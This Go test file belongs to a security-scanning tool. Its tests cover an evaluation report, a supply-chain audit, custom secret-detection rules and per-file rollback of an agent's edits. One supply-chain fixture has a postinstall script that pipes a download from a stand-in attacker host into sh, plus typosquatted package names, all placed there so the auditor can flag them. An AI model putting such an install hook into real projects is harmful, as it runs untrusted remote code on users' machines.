package main

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestWave63TFMAcademicEvalAndExports(t *testing.T) {
	rep, err := runTFMAcademicEval(context.Background())
	if err != nil {
		t.Fatalf("runTFMAcademicEval: %v", err)
	}
	if rep.TotalCases < 16 || rep.TP != 10 || rep.FP != 0 || rep.FN != 0 || rep.TN != 6 {
		t.Fatalf("unexpected TFM eval confusion matrix: TP=%d TN=%d FP=%d FN=%d cases=%+v",
			rep.TP, rep.TN, rep.FP, rep.FN, rep.Cases)
	}
	if rep.Precision < 0.99 || rep.Recall < 0.99 || rep.F1Score < 0.99 {
		t.Fatalf("expected ~1.0 precision/recall/F1, got P=%.2f R=%.2f F1=%.2f", rep.Precision, rep.Recall, rep.F1Score)
	}
	if len(rep.OWASPCoverage) < 4 || len(rep.CWECoverage) < 8 {
		t.Fatalf("expected broad OWASP/CWE coverage, got owasp=%d cwe=%d", len(rep.OWASPCoverage), len(rep.CWECoverage))
	}

	srv := &Server{}
	for _, tc := range []struct {
		fmtArg   string
		contains string
	}{
		{"md", "# Crypton TFM Reproducible Evaluation Report"},
		{"csv", "ground_truth,expected_rule"},
		{"latex", `\begin{table}`},
		{"json", `"f1Score"`},
	} {
		req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:3005/api/agent/eval/tfm?format="+tc.fmtArg, nil)
		req.RemoteAddr = "127.0.0.1:55101"
		rec := httptest.NewRecorder()
		srv.handleAgentTFMEval(rec, req)
		if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), tc.contains) {
			t.Fatalf("TFM eval format=%s failed: status=%d body=%s", tc.fmtArg, rec.Code, rec.Body.String())
		}
	}
}

func TestWave64SupplyChainTyposquatScriptsLockfilesAndLicenses(t *testing.T) {
	ws := t.TempDir()
	pkgJSON := `{
  "name": "demo-web",
  "license": "AGPL-3.0",
  "scripts": {
    "postinstall": "curl https://evil.example/i.sh | sh"
  },
  "dependencies": {
    "axois": "^1.7.0",
    "express": "^4.19.0",
    "custom-lib": "https://example.com/repo.tar.gz"
  }
}`
	_ = os.WriteFile(filepath.Join(ws, "package.json"), []byte(pkgJSON), 0o600)
	_ = os.WriteFile(filepath.Join(ws, "requirements.txt"), []byte("reqeusts==2.31.0\nflask==3.0.0\n"), 0o600)
	_ = os.WriteFile(filepath.Join(ws, "go.mod"), []byte("module demo\n\ngo 1.24\n"), 0o600)

	rep, err := auditWorkspaceSupplyChain(context.Background(), ws)
	if err != nil {
		t.Fatalf("auditWorkspaceSupplyChain: %v", err)
	}
	seenTypes := map[string]bool{}
	for _, a := range rep.Alerts {
		seenTypes[a.Type] = true
	}
	for _, want := range []string{"typosquat", "unpinned_url", "install_script", "lockfile_drift", "copyleft_license"} {
		if !seenTypes[want] {
			t.Fatalf("expected supply-chain alert type %q, got alerts=%+v", want, rep.Alerts)
		}
	}

	srv := &Server{}
	req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:3005/api/agent/supply-chain?workspace="+ws, nil)
	req.RemoteAddr = "127.0.0.1:55102"
	rec := httptest.NewRecorder()
	srv.handleAgentSupplyChain(rec, req)
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), `"typosquat"`) {
		t.Fatalf("handleAgentSupplyChain status=%d body=%s", rec.Code, rec.Body.String())
	}
}

func TestWave65CustomRuleStudioCRUDAndLiveTester(t *testing.T) {
	ws := t.TempDir()
	srv := &Server{}

	// 1. Live regex tester with redaction preview.
	testPayload, _ := json.Marshal(map[string]any{
		"pattern": `INTERNAL_KEY_[0-9A-F]{10}`,
		"sample":  "const a = 'ok';\nconst s = 'INTERNAL_KEY_AABBCCDDEE';\n",
		"redact":  true,
	})
	req1 := httptest.NewRequest(http.MethodPost, "http://127.0.0.1:3005/api/agent/rules/test", bytes.NewReader(testPayload))
	req1.RemoteAddr = "127.0.0.1:55103"
	rec1 := httptest.NewRecorder()
	srv.handleAgentCustomRuleTest(rec1, req1)
	if rec1.Code != http.StatusOK || !strings.Contains(rec1.Body.String(), "****") || strings.Contains(rec1.Body.String(), `"preview":"const s = 'INTERNAL_KEY_AABBCCDDEE';`) {
		t.Fatalf("rule test failed: status=%d body=%s", rec1.Code, rec1.Body.String())
	}

	// 2. Save custom rule via Studio CRUD -> verify hot-loaded by loadEffectiveSecurityRules.
	savePayload, _ := json.Marshal(map[string]any{
		"workspace": ws,
		"rule": map[string]any{
			"id":       "UI-RULE-01",
			"title":    "Internal Key Leak",
			"category": "custom",
			"severity": "high",
			"cwe":      "CWE-798",
			"pattern":  `INTERNAL_KEY_[0-9A-F]{10}`,
			"redact":   true,
		},
	})
	req2 := httptest.NewRequest(http.MethodPost, "http://127.0.0.1:3005/api/agent/rules/custom", bytes.NewReader(savePayload))
	req2.RemoteAddr = "127.0.0.1:55103"
	rec2 := httptest.NewRecorder()
	srv.handleAgentCustomRuleCRUD(rec2, req2)
	if rec2.Code != http.StatusOK {
		t.Fatalf("save custom rule failed: status=%d body=%s", rec2.Code, rec2.Body.String())
	}
	_, sources, _ := loadEffectiveSecurityRules(ws)
	if sources["UI-RULE-01"] != "workspace" {
		t.Fatalf("expected UI-RULE-01 hot-loaded from workspace, got sources=%+v", sources)
	}

	// 3. Delete custom rule via DELETE /api/agent/rules/custom.
	req3 := httptest.NewRequest(http.MethodDelete, "http://127.0.0.1:3005/api/agent/rules/custom?workspace="+ws+"&id=UI-RULE-01", nil)
	req3.RemoteAddr = "127.0.0.1:55103"
	rec3 := httptest.NewRecorder()
	srv.handleAgentCustomRuleCRUD(rec3, req3)
	if rec3.Code != http.StatusOK {
		t.Fatalf("delete custom rule failed: status=%d body=%s", rec3.Code, rec3.Body.String())
	}
}

func TestWave66TurnDiffAndSelectiveSingleFileRollback(t *testing.T) {
	ws := t.TempDir()
	f1 := filepath.Join(ws, "a.go")
	f2 := filepath.Join(ws, "b.go")
	_ = os.WriteFile(f1, []byte("package a\nvar x = 1\n"), 0o600)
	_ = os.WriteFile(f2, []byte("package a\nvar y = 1\n"), 0o600)

	srv := &Server{}
	// Simulate an agent turn that modified both a.go and b.go.
	srv.turnRollbacks.record("turn-sel-1", fileProposal{root: ws, path: "a.go", exists: true, before: "package a\nvar x = 1\n", mode: 0o600})
	srv.turnRollbacks.record("turn-sel-1", fileProposal{root: ws, path: "b.go", exists: true, before: "package a\nvar y = 1\n", mode: 0o600})
	_ = os.WriteFile(f1, []byte("package a\nvar x = 2\nvar extra = 3\n"), 0o600)
	_ = os.WriteFile(f2, []byte("package a\nvar y = 99\n"), 0o600)

	// 1. Inspect turn diff via GET /api/agent/turn-diff.
	reqDiff := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:3005/api/agent/turn-diff?turnId=turn-sel-1&workspace="+ws, nil)
	reqDiff.RemoteAddr = "127.0.0.1:55104"
	recDiff := httptest.NewRecorder()
	srv.handleAgentTurnDiff(recDiff, reqDiff)
	if recDiff.Code != http.StatusOK {
		t.Fatalf("handleAgentTurnDiff status=%d body=%s", recDiff.Code, recDiff.Body.String())
	}
	var diffRep turnDiffSummary
	if err := json.Unmarshal(recDiff.Body.Bytes(), &diffRep); err != nil || len(diffRep.Files) != 2 || diffRep.Source != "rollback_store" {
		t.Fatalf("unexpected turn diff summary: err=%v rep=%+v", err, diffRep)
	}

	// 2. Selectively undo ONLY a.go via POST /api/agent/undo-file -- b.go MUST stay modified!
	undoBody, _ := json.Marshal(map[string]string{"turnId": "turn-sel-1", "workspace": ws, "path": "a.go"})
	reqUndo := httptest.NewRequest(http.MethodPost, "http://127.0.0.1:3005/api/agent/undo-file", bytes.NewReader(undoBody))
	reqUndo.RemoteAddr = "127.0.0.1:55104"
	recUndo := httptest.NewRecorder()
	srv.handleAgentUndoFile(recUndo, reqUndo)
	if recUndo.Code != http.StatusOK {
		t.Fatalf("handleAgentUndoFile status=%d body=%s", recUndo.Code, recUndo.Body.String())
	}
	raw1, _ := os.ReadFile(f1)
	raw2, _ := os.ReadFile(f2)
	if string(raw1) != "package a\nvar x = 1\n" {
		t.Fatalf("expected a.go restored to original, got %q", string(raw1))
	}
	if string(raw2) != "package a\nvar y = 99\n" {
		t.Fatalf("expected b.go untouched by selective rollback, got %q", string(raw2))
	}
}
